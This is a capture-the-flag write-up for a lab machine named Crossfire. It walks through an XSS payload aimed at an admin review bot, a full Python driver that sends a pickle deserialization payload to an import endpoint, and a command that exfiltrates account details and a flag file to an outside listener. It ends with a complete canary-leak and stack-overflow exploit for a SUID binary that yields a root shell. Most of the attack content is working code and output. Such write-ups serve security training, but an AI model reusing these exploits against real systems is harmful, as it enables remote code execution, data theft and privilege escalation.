![cover](images/crossfire/cover.jpg)

## Overview

Crossfire is a hard Linux machine. A support ticketing app with three vhosts (support, admin, and a public site), a bot that reviews every ticket with a real headless Chrome, and a brutal intended path that ends in a custom SUID binary. This was the longest fight of the competition.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.99.14
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8080/tcp open  http-proxy
```

Three vhosts share one host:

```bash
$ curl -s -H "Host: crossfire.ulfr" http://10.10.99.14/ | grep -o "<title>[^<]*"
$ curl -s -H "Host: support.crossfire.ulfr" http://10.10.99.14/ | grep -o "<title>[^<]*"
$ curl -s -H "Host: admin.crossfire.ulfr" http://10.10.99.14/admin/login | grep -o "<title>[^<]*"
```

![the Crossfire public site](images/crossfire/public_site.png)

The support site lets anyone open a ticket, and every ticket gets opened, in ID order, by a review bot running HeadlessChrome with a valid admin session. The admin import endpoint is the prize, but it needs an admin session.

## The bot and the XSS (competition path)

The ticket body lands in the page, so the attack is XSS aimed at the bot rather than at a human. Once the bot executes your JS, it does so with its admin cookies in scope. The wrinkle is that the app has no CORS headers, but same origin pages do not need them, so the payload runs inside the bot's tab, fetches the admin token endpoint, and posts an import:

```bash
fetch('/api/token', {credentials:'include'})
  .then(r => r.json())
  .then(t => fetch('/api/import', {
    method:'POST',
    headers:{'X-CSRF-Token': t.csrf},
    body: JSON.stringify({bundle: PICKLE_B64})
  }))
```

Two bot quirks cost time: alert() freezes it forever, images are blocked, and after a mid competition change the body renders via innerHTML so raw script tags stopped executing. The reliable vector ended up being an img onerror attribute that dynamically injects a script element.

## The admin route, no bot required (replay path)

On the replay the same goal falls out of source code exfiltration instead. The app source recovered after the first foothold carries the admin credentials in plain text, so a fresh build lets you log straight into the admin panel:

```bash
$ curl -s -X POST http://10.10.99.14/admin/login -H 'Host: admin.crossfire.ulfr' \
    --data "username=ops-admin&password=T0paz-Archive-61" -c jar.txt
$ CSRF=$(curl -s -b jar.txt -H 'Host: admin.crossfire.ulfr' http://10.10.99.14/api/token | jq -r .csrf)
```

![logged into the Crossfire admin panel](images/crossfire/admin_dashboard.png)

## The vulnerable import endpoint

The admin import handler from the exfiltrated app source, loot/src.py:

```bash
@app.route("/api/import", methods=["POST", "OPTIONS"])
@host_required(ADMIN_HOST)
@admin_login_required
def api_import():
    if request.method == "OPTIONS":
        return "", 204
    # Vulnerability for the exercise: an authenticated automation import accepts
    # Python's native object serialization without restricting global constructors.
    if request.headers.get("X-CSRF-Token") != session.get("csrf"):
        abort(403)
    encoded = request.get_json(silent=True, force=False) or {}
    blob = base64.b64decode(encoded.get("bundle", ""), validate=True)
    pickle.loads(blob)  # noqa: S301 - intentionally vulnerable CTF service
    return jsonify(status="imported")
```

The full driver, login plus csrf plus import:

```bash
#!/usr/bin/env python3
# drive.py - admin login -> csrf -> pickle import as the support user
import base64, json, os, subprocess, sys

TARGET = "http://10.10.99.14"
HOST = "admin.crossfire.ulfr"
JAR = "/tmp/cf-jar.txt"

def bundle(cmd):
    import pickle
    class RCE:
        def __reduce__(self):
            return (os.system, (cmd,))
    return base64.b64encode(pickle.dumps(RCE(), protocol=4)).decode()

def curl(args, timeout=120):
    out = subprocess.run(["curl", "-s", "-m", str(timeout), "-H", "Host: " + HOST,
                          "-c", JAR, "-b", JAR] + args, capture_output=True, text=True)
    return out.stdout

def run(cmd):
    curl(["-X", "POST", TARGET + "/admin/login",
          "--data", "username=ops-admin&password=T0paz-Archive-61"])
    csrf = json.loads(curl([TARGET + "/api/token"]))["csrf"]
    b = bundle(cmd)
    out = curl(["-X", "POST", TARGET + "/api/import",
                "-H", "Content-Type: application/json",
                "-H", "X-CSRF-Token: " + csrf,
                "--data", json.dumps({"bundle": b})])
    print("CSRF=%s IMPORT=%r" % (csrf[:12], out[:120]))

run(sys.argv[1] if len(sys.argv) > 1 else "id")
```

Two generator gotchas: bundles must be extracted with the full base64 including padding, and calling os.system directly at payload build time executes on your own box and hangs. Output comes back over HTTP because the container has no curl, python urllib works:

```bash
$ python3 drive.py "python3 -c 'import urllib.request,os; urllib.request.urlopen(\"http://10.10.0.186:8898/u\", data=os.popen(\"id; hostname; pwd; cat /home/support/user.txt\").read().encode())'"
uid=1000(support) gid=1000(support) groups=1000(support)
/opt/crossfire/app
nestcon{crossfire_user_e216f0bc3c2d}
```

![pickle RCE as the support user and the user flag](images/crossfire/t2_user.png)

## Enumeration: SUID surface

support has no sudo, but the SUID surface has one interesting entry:

```bash
$ find / -perm -4000 -type f 2>/dev/null
/usr/local/bin/maintctl
/usr/bin/newgrp
...
$ ls -la /usr/local/bin/maintctl
-rwsr-xr-x 1 root root 14392 Nov 8 00:08 /usr/local/bin/maintctl
```

/usr/local/bin/maintctl is SUID root and it is custom. It has two bugs in one process: a format string, printf(buf) on our input, and a stack overflow in a later read of 0x200 bytes into a 0x50 buffer. The disassembly shows the flow: fgets the label, printf it, fwrite the note prompt, then the overflowing read:

```bash
12a4:  lea  rax,[rbp-0x90]     ; our label buffer
12ac:  call 1060 <printf@plt>    ; printf(buf) - the format string
12d4:  lea  rax,[rbp-0x50]     ; 0x50 byte note buffer
12d8:  mov  edx,0x200           ; read 0x200 bytes into it - the overflow
12e5:  call 1070 <read@plt>
```

The format string leaks the canary and a saved return address, which gives the binary base since the helper we want is at a fixed offset, a dead code path at +0x11b9 that execve's /bin/bash -p.

## Privilege escalation: the SUID exploit

Everything has to happen in one process, because the canary is fresh per exec. A pty driver leaks, then sends the payload into the same instance, and talks to the root shell:

```bash
#!/usr/bin/env python3
# cfx_pwn3.py - leak canary+ret, overflow the note read, talk to bash -p
import os, pty, struct, time, subprocess, urllib.request, re, tty, termios

master, slave = pty.openpty()
tty.setraw(master, termios.TCSANOW)
p = subprocess.Popen(["/usr/local/bin/maintctl"], stdin=slave, stdout=slave, stderr=slave, close_fds=True)
os.close(slave)
time.sleep(0.4)

os.write(master, b"X%23$p.%25$p\n")          # canary at %23$p, saved ret at %25$p
buf = b""
deadline = time.time() + 8
while b"Maintenance note:" not in buf and time.time() < deadline:
    buf += os.read(master, 4096)
m = re.search(rb"X(0x[0-9a-f]+)\.(0x[0-9a-f]+)", buf)
canary = int(m.group(1), 16); ret = int(m.group(2), 16)
base = ret - 0x131f; target = base + 0x11b9

payload = b"A" * 0x48 + struct.pack("<Q", canary) + b"B" * 8 + struct.pack("<Q", target) + b"\n"
os.write(master, payload)                     # the note read consumes this
time.sleep(1.2)
os.write(master, b"id; cat /root/root.txt\n")
time.sleep(1.5)
out = os.read(master, 65536)
print(out.decode(errors="replace"))
```

```bash
$ python3 cfx_pwn3.py
canary=0x624148f3c7438200 base=0x5a9d9ed9b000 target=0x5a9d9ed9c1b9
bash-5.2# id
uid=1000(support) gid=1000(support) euid=0(root)
bash-5.2# cat /root/root.txt
nestcon{crossfire_root_91a6e712366a}
```

![the format string leak and the root shell](images/crossfire/t3_root.png)

## Flags

```bash
user  nestcon{crossfire_user_e216f0bc3c2d}
root  nestcon{crossfire_root_91a6e712366a}
```

Crossfire rewarded patience more than any other box. The whole thing hinged on noticing that the bot's browser context was itself the privilege you needed, and later that a dead code path in a SUID binary is just a ROP gadget with extra steps.
